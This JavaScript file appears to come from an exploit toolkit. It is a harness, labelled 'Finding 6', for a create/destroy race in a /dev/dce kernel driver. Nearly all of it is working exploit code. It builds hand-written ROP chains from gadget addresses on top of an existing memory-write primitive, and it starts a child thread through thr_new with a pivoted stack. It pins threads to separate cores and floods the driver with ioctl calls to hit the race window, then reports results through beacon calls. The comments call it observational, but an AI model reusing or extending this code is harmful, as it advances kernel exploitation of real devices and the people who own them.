// Finding 6 — dce create/destroy race, OBSERVATIONAL harness (v2).
//
// v2 over v1: (1) raw per-round ioctl return logging (not just buckets);
// (2) a sustained 48-destroy child so it overlaps main's whole loop;
// (3) best-effort cpuset_setaffinity pinning of main and child to different
// cores for true parallelism (failures are non-fatal, just logged).
//
// Still non-destructive by construction: single id (0x10) -> at most one live
// EOP -> dce_alloc_eop never exhausts its 32-slot pool -> the race stays in the
// benign region (a); no reclaim object is sprayed. We only MEASURE.
//
// Swap over payload.js. Fallbacks: dce_shakedown.js (v0), payload.probes.js, payload.f12.js.

const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
// O_RDWR (=2) from core.js — do not redeclare.
const SYS_THR_NEW = 0x1c7;
const SYS_THR_EXIT = 0x1af;
const SYS_CPUSET_SETAFFINITY = 0x1e8; // 488
const DCE_IOCTL = 0xc0588212;
const DCE_F = 0x1000; // id 0x10
const OP_CREATE = 0;
const OP_DESTROY = 1;
const OP_QUERY = 2;

const CPU_LEVEL_WHICH = 3;
const CPU_WHICH_TID = 1;
const CPUSET_SIZE = 0x10; // cpuset_t bytes
const MAIN_CORE = 4;
const CHILD_CORE = 5;

const CHILD_DESTROYS = 48; // unrolled (own buffer, not ROP-budget bound)
const MAIN_ROUNDS = 10; // create+query pairs; main ROP budget ~= 72 + 42*rounds + 3*destroys < 768
const CHILD_DONE = 0xd02e;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let race = null;

function mk_dce_arg(op) {
  const a = malloc(0x58);
  for (let i = 0; i < 0x58; i += 8) write64(a + i, 0);
  write32(a + 0x00, op);
  write32(a + 0x04, DCE_F);
  return a;
}

function mk_cpuset_mask(core) {
  const m = malloc(CPUSET_SIZE);
  write64(m + 0, 0);
  write64(m + 8, 0);
  // set bit `core` in the little-endian mask
  const byte = core >> 3;
  write8(m + byte, 1 << (core & 7));
  return m;
}

function poc_run() {
  const backing = native_context.stage.backing;
  const t = native_context.targets;

  const path = malloc(16);
  const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const create_arg = mk_dce_arg(OP_CREATE);
  const query_arg = mk_dce_arg(OP_QUERY);
  const destroy_arg = mk_dce_arg(OP_DESTROY);
  const main_mask = mk_cpuset_mask(MAIN_CORE);
  const child_mask = mk_cpuset_mask(CHILD_CORE);

  // ---- child: pin to CHILD_CORE, then unrolled destroy-spam, then exit ----
  const child_rop = malloc(0x1800);
  const child_stack = malloc(0x100);
  const child_tls = malloc(0x100);
  for (let i = 0; i < 0x100; i += 8) write64(child_tls + i, 0);
  const child_marker = malloc(8);
  write64(child_marker, 0);
  const thr_param = malloc(0x68);
  for (let i = 0; i < 0x68; i += 8) write64(thr_param + i, 0);

  const fd_slots = [];
  let p = child_rop;
  const emit = (v) => {
    write64(p, v);
    p += 8;
  };
  // cpuset_setaffinity(CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, CPUSET_SIZE, child_mask)
  emit(t.pop_rax); emit(SYS_CPUSET_SETAFFINITY);
  emit(t.pop_rdi); emit(CPU_LEVEL_WHICH);
  emit(t.pop_rsi); emit(CPU_WHICH_TID);
  emit(t.pop_rdx); emit(-1);
  emit(t.pop_rcx); emit(CPUSET_SIZE);
  emit(t.pop_r8); emit(child_mask);
  emit(t.syscall_wrapper);
  // destroy spam
  for (let k = 0; k < CHILD_DESTROYS; k++) {
    emit(t.pop_rax); emit(SYS_IOCTL);
    emit(t.pop_rdi); fd_slots.push(p); emit(0); // fd (patched by store_abs)
    emit(t.pop_rsi); emit(DCE_IOCTL);
    emit(t.pop_rdx); emit(destroy_arg);
    emit(t.syscall_wrapper);
  }
  // done-marker then thr_exit(0)
  emit(t.pop_rdi); emit(child_marker);
  emit(t.pop_rax); emit(CHILD_DONE);
  emit(t.store_rax);
  emit(t.pop_rax); emit(SYS_THR_EXIT);
  emit(t.pop_rdi); emit(0);
  emit(t.syscall_wrapper);

  // child entry: start_func=pop_rsp; tf_rsp = ((stack_base+stack_size)&~0xf)-8 = child_stack+0xe8
  write64(child_stack + 0xe8, child_rop);
  write64(thr_param + 0x00, t.pop_rsp);
  write64(thr_param + 0x10, child_stack);
  write64(thr_param + 0x18, 0xf0);
  write64(thr_param + 0x20, child_tls);
  write64(thr_param + 0x28, 0x100);

  race = { backing, marker_off: child_marker - backing, rounds: MAIN_ROUNDS, first_slot: 4 };

  // main: pin self, open (fd -> main ioctls via {fd:true} and child ROP via store_abs),
  // spawn child, then the concurrent create/query loop.
  const pin = poc_syscall(SYS_CPUSET_SETAFFINITY, [CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, CPUSET_SIZE, main_mask]);
  const op = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]);
  op.socket = true;
  op.store_abs = fd_slots;
  const spawn = poc_syscall(SYS_THR_NEW, [thr_param, 0x68]);

  const calls = [pin, op, spawn];
  for (let k = 0; k < MAIN_ROUNDS; k++) {
    const cr = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, create_arg]);
    cr.fd = true;
    const q = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, query_arg]);
    q.fd = true;
    calls.push(cr, q);
  }
  // slots: 0 getpid, 1 cpuset(main), 2 open, 3 thr_new, 4 create0, 5 query0, ...
  return calls;
}

function poc_main() {
  if (!race) {
    beacon('DCE2', 'race missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const marker = stage_view.getUint32(race.marker_off, true) >>> 0;

  beacon(
    'DCE2',
    `pin_main=${slot(1)} open=${slot(2)} thr_new=${slot(3)} child_done=${marker === CHILD_DONE ? 1 : 0}(0x${marker.toString(16)})`,
  );
  flush_beacons();

  let creates = '';
  let queries = '';
  let fresh = 0;
  let hits = 0;
  for (let k = 0; k < race.rounds; k++) {
    const cr = slot(race.first_slot + 2 * k);
    const q = slot(race.first_slot + 2 * k + 1);
    creates += (k ? ',' : '') + cr;
    queries += (k ? ',' : '') + q;
    if (cr === 0) fresh++;
    if (cr === 0 && q < 0) hits++;
  }
  beacon('DCE2', `create_raw=[${creates}]`);
  flush_beacons();
  beacon('DCE2', `query_raw=[${queries}]`);
  flush_beacons();
  beacon('DCE2', `fresh_creates=${fresh} window_hits=${hits} (pin ret 0 = pinned; raw values reveal dup/gone errno)`);
  flush_beacons();
}
